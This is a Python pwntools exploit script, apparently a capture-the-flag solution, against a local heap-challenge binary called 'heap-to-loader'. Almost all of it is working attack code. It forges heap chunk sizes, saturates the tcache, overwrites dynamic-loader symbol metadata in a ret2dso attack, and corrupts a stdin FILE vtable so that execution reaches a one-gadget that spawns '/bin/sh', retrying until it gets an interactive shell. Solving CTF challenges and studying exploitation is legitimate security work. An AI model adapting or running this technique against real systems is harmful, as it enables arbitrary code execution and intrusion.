from pwn import *

context.binary = elf = ELF("dist/heap-to-loader", checksec=False)
context.log_level = "info"

# -------------------------------------------------
# Heap interaction primitives
# -------------------------------------------------
def heap_alloc(io, slot, size, data=b"A"):
    io.sendline(b"1")
    io.sendline(str(slot).encode())
    io.sendline(str(size).encode())
    io.sendline(data)

def heap_byte_write(io, slot, offset, byte_hex):
    io.sendline(b"2")
    io.sendline(str(slot).encode())
    io.sendline(str(offset).encode())
    io.sendline(byte_hex)

def heap_free(io, slot):
    io.sendline(b"3")
    io.sendline(str(slot).encode())

# -------------------------------------------------
# Derived libc-relative write primitive
# -------------------------------------------------
def libc_relative_write(io, anchor_slot, relative_offset, payload: bytes):
    for i, b in enumerate(payload):
        heap_byte_write(io, anchor_slot, relative_offset + i, f"{b:02x}".encode())


# glibc 2.35-0ubuntu3.5 (ubuntu:22.04@sha256:bbf3d1b... = jammy-20231211.1)
ONE_GADGET_OFFSET = 0x12de18  # execve("/bin/sh", rsi, rdx) @ 0xebc88 — see README §14.1
LD_LIBC_DRIFT     = 0x18560   # ld_base - stdin_addr, measured via /proc/<pid>/maps inside
                               # THIS jail (nsjail disables inter-library ASLR here — see
                               # README §14.2). Not guaranteed on a different jail/runtime,
                               # hence the retry loop below rather than a single attempt.

found = False
attempt = 1

while not found:
    io = None
    try:
        log.info(f"Attempt: {attempt}")
        io = remote("localhost", 1447)

        # -------------------------------------------------
        # Phase 1 — Heap grooming and chunk size forgery
        # -------------------------------------------------
        for i in range(8):
            heap_alloc(io, i, 0x30)

        # Forge adjacent chunk size fields to 0x291
        for i in range(7):
            heap_byte_write(io, 0, (i * 0x40) + 0x38, b"91")
            heap_byte_write(io, 0, (i * 0x40) + 0x39, b"02")

        # -------------------------------------------------
        # Phase 2 — Tcache saturation
        # -------------------------------------------------
        for i in range(8):
            heap_free(io, i)

        # -------------------------------------------------
        # Phase 3 — Free heap base
        # -------------------------------------------------
        heap_free(io, -4)

        # Force unsorted bin allocation
        heap_alloc(io, 0, 0x80, p16(1) * 4)

        # Allocation backed by libc arena structures
        heap_alloc(io, 1, 0x30)

        # -------------------------------------------------
        # Phase 4 — Transition to loader metadata (ret2dso)
        # -------------------------------------------------
        ARENA_TO_STDIN_OFFSET     = -0x240
        STDIN_VTABLE_OFFSET       = 0xd8
        LINKMAP_SYMTAB_OFFSET     = 0xb60
        DSO_SYMBOL_OFFSET         = 0x208
        LD_WRITABLE_BASE_OFFSET   = 0x3a000

        forged_st_value = (
            -(LD_LIBC_DRIFT + ONE_GADGET_OFFSET)
            & 0xffffffffffffffff
        )

        forged_symbol = (
            p64(0x19) +                     # st_name (copied)
            p64(0xd001200000020) +          # metadata fields
            p64(forged_st_value)            # forged st_value
        )

        # Redirect DT_SYMTAB inside loader metadata
        target = (
            ARENA_TO_STDIN_OFFSET
            + LD_LIBC_DRIFT
            + LD_WRITABLE_BASE_OFFSET
            + LINKMAP_SYMTAB_OFFSET
        )
        libc_relative_write(io, 1, target, b"\xf0")

        # Overwrite a concrete Elf64_Sym entry
        target = (
            ARENA_TO_STDIN_OFFSET
            + LD_LIBC_DRIFT
            + LD_WRITABLE_BASE_OFFSET
            + DSO_SYMBOL_OFFSET
        )
        libc_relative_write(io, 1, target, forged_symbol)

        # -------------------------------------------------
        # Phase 5 — Trigger runtime resolution via FILE corruption
        # -------------------------------------------------
        target = ARENA_TO_STDIN_OFFSET + STDIN_VTABLE_OFFSET + 7
        libc_relative_write(io, 1, target, b"\xff")

        io.sendline(b"id")
        if b"uid" in io.clean(timeout=2):
            found = True
            io.interactive()

    except Exception:
        pass
    finally:
        if io is not None and not found:
            io.close()
        attempt += 1
